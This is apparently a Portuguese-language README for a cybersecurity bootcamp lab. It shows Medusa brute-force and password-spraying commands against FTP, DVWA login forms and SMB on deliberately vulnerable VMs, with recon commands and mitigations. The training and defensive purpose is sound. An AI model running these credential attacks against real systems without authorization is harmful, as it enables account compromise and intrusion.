# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

Projeto desenvolvido como desafio prático do **Bootcamp de Cibersegurança — DIO**, com o objetivo de simular ataques de força bruta em ambiente controlado e exercitar medidas de prevenção.

> ⚠️ **Aviso legal:** todos os testes foram realizados em um laboratório isolado (rede host-only), contra máquinas intencionalmente vulneráveis (Metasploitable 2 e DVWA) criadas para fins educacionais. Realizar ataques de força bruta contra sistemas sem autorização explícita é crime (Lei 12.737/2012 e Art. 154-A do Código Penal brasileiro). Use este material apenas em ambientes próprios ou com autorização formal.

## 📑 Sumário

1. [Objetivos](#-objetivos)
2. [Arquitetura do Laboratório](#-arquitetura-do-laboratório)
3. [Configuração do Ambiente](#-configuração-do-ambiente)
4. [Reconhecimento](#-reconhecimento)
5. [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
6. [Cenário 2 — Força Bruta no DVWA (HTTP)](#-cenário-2--força-bruta-no-dvwa-http)
7. [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
8. [Resumo dos Resultados](#-resumo-dos-resultados)
9. [Mitigações e Boas Práticas](#-mitigações-e-boas-práticas)
10. [Lições Aprendidas](#-lições-aprendidas)
11. [Estrutura do Repositório](#-estrutura-do-repositório)
12. [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender na prática como funcionam ataques de força bruta (dicionário e password spraying) em diferentes serviços: FTP, aplicação web (DVWA) e SMB.
- Utilizar o **Medusa** no **Kali Linux** para auditoria de segurança em ambiente de laboratório.
- Enumerar usuários e serviços com **Nmap** e **enum4linux**.
- Documentar todo o processo de forma clara, com comandos, evidências e análise de resultados.
- Propor medidas de mitigação para cada vetor explorado.

## 🏗 Arquitetura do Laboratório

| Máquina | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Atacante — Medusa, Nmap, enum4linux | 192.168.56.101 |
| Metasploitable 2 | Alvo — FTP, SMB | 192.168.56.102 |
| DVWA (sobre Metasploitable 2 ou VM própria) | Alvo — aplicação web vulnerável | 192.168.56.102 |

As duas VMs foram configuradas no **VirtualBox** em **rede interna (host-only)**, isolando o laboratório da rede local e da internet.

## ⚙️ Configuração do Ambiente

1. Criação de uma rede *Host-only* no VirtualBox (ex.: `vboxnet0`).
2. VM **Kali Linux** com adaptador de rede em modo *Host-only*.
3. VM **Metasploitable 2** com adaptador de rede em modo *Host-only*.
4. Verificação de conectividade entre as VMs:

```bash
ping 192.168.56.102
```

5. Instalação/verificação das ferramentas no Kali:

```bash
sudo apt update
sudo apt install medusa nmap enum4linux smbclient -y
```

## 🔍 Reconhecimento

Varredura de portas e serviços no alvo:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.102
```

Enumeração de usuários e compartilhamentos SMB:

```bash
enum4linux -a 192.168.56.102 | tee scripts/enum4linux_output.txt
```

Script equivalente: [`scripts/recon.sh`](scripts/recon.sh)

## 🧨 Cenário 1 — Força Bruta em FTP

**Wordlists:** [`wordlists/users.txt`](wordlists/users.txt) e [`wordlists/passwords.txt`](wordlists/passwords.txt)

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M ftp \
  -t 6
```

| Flag | Significado |
|---|---|
| `-h` | Host de destino |
| `-U` | Wordlist de usuários |
| `-P` | Wordlist de senhas |
| `-M` | Módulo do serviço (ftp) |
| `-t` | Threads simultâneas |

Script equivalente: [`scripts/ftp-bruteforce.sh`](scripts/ftp-bruteforce.sh)

📸 *Evidência: `images/01-medusa-ftp-resultado.png`*

**Resultado:** credencial válida localizada e validada com login manual via `ftp 192.168.56.102`.

## 🌐 Cenário 2 — Força Bruta no DVWA (HTTP)

As credenciais de teste foram identificadas inspecionando a requisição do formulário de login do DVWA (DevTools → Network), obtendo os campos `username`, `password` e `Login`, além da mensagem exibida em caso de falha (`Login failed`).

**Wordlists:** [`wordlists/users_dvwa.txt`](wordlists/users_dvwa.txt) e [`wordlists/passwords_dvwa.txt`](wordlists/passwords_dvwa.txt)

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users_dvwa.txt \
  -P wordlists/passwords_dvwa.txt \
  -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=USER&password=PASS&Login=Login' \
  -m FAIL:'Login failed' \
  -t 6
```

Script equivalente: [`scripts/dvwa-bruteforce.sh`](scripts/dvwa-bruteforce.sh)

📸 *Evidência: `images/02-medusa-dvwa-resultado.png`*

**Resultado:** login válido encontrado e confirmado diretamente na interface do DVWA.

## 🪪 Cenário 3 — Password Spraying em SMB

Diferente do brute force tradicional (muitas senhas por usuário), o *password spraying* testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta por tentativas excessivas.

1. Enumeração de usuários válidos:

```bash
enum4linux -U 192.168.56.102
```

2. Spraying com Medusa:

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users_smb.txt \
  -P wordlists/spray_passwords.txt \
  -M smbnt \
  -t 4
```

3. Validação do acesso encontrado:

```bash
smbclient -L 192.168.56.102 -U <usuario_valido>
```

Script equivalente: [`scripts/smb-spray.sh`](scripts/smb-spray.sh)

📸 *Evidência: `images/03-enum4linux-usuarios.png`*, `images/04-medusa-smb-resultado.png`

**Resultado:** compartilhamentos listados com sucesso após identificação de credencial válida.

## 📊 Resumo dos Resultados

| Cenário | Serviço | Comando-chave | Credencial encontrada |
|---|---|---|---|
| 1 | FTP | `medusa -M ftp` | *(preencher com o resultado real)* |
| 2 | DVWA (HTTP) | `medusa -M http` | *(preencher com o resultado real)* |
| 3 | SMB | `medusa -M smbnt` | *(preencher com o resultado real)* |

## 🛡 Mitigações e Boas Práticas

- **Políticas de senha:** exigir senhas longas, complexas e únicas; proibir senhas padrão/fracas (ex.: `123456`, `password`).
- **Bloqueio de conta (account lockout):** travar temporariamente a conta após N tentativas falhas, mitigando força bruta e spraying.
- **MFA (autenticação multifator):** adicionar uma segunda camada de verificação, tornando credenciais vazadas insuficientes para acesso.
- **Redução de exposição de serviços:** desabilitar FTP anônimo/sem criptografia, preferir SFTP/FTPS; restringir SMB e portas administrativas por firewall/VPN.
- **Rate limiting e CAPTCHA:** em aplicações web, limitar tentativas de login por IP/usuário e exigir CAPTCHA após falhas repetidas.
- **Monitoramento e auditoria:** registrar e alertar tentativas de login falhas repetidas (SIEM/fail2ban), permitindo resposta rápida a ataques em andamento.
- **Segmentação de rede:** isolar serviços críticos, impedindo que o comprometimento de um host facilite o movimento lateral.

## 🧠 Lições Aprendidas

- Senhas fracas e padrão continuam sendo o vetor de entrada mais comum em ambientes reais.
- O *password spraying* é mais furtivo que o brute force tradicional e exige detecção baseada em padrões (muitos usuários, poucas tentativas cada).
- Ferramentas simples como Medusa, combinadas com boa enumeração prévia (Nmap, enum4linux), são extremamente eficazes contra ambientes mal configurados.
- Medidas básicas (lockout, MFA, rate limiting) elevam significativamente o custo de um ataque de força bruta.

## 📁 Estrutura do Repositório

```
dio-medusa-bruteforce/
├── README.md
├── images/              # Capturas de tela das execuções
├── scripts/
│   ├── recon.sh
│   ├── ftp-bruteforce.sh
│   ├── dvwa-bruteforce.sh
│   └── smb-spray.sh
└── wordlists/
    ├── users.txt
    ├── passwords.txt
    ├── users_dvwa.txt
    ├── passwords_dvwa.txt
    ├── users_smb.txt
    └── spray_passwords.txt
```

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

Projeto desenvolvido para o Bootcamp de Cibersegurança da [DIO](https://web.dio.me/).
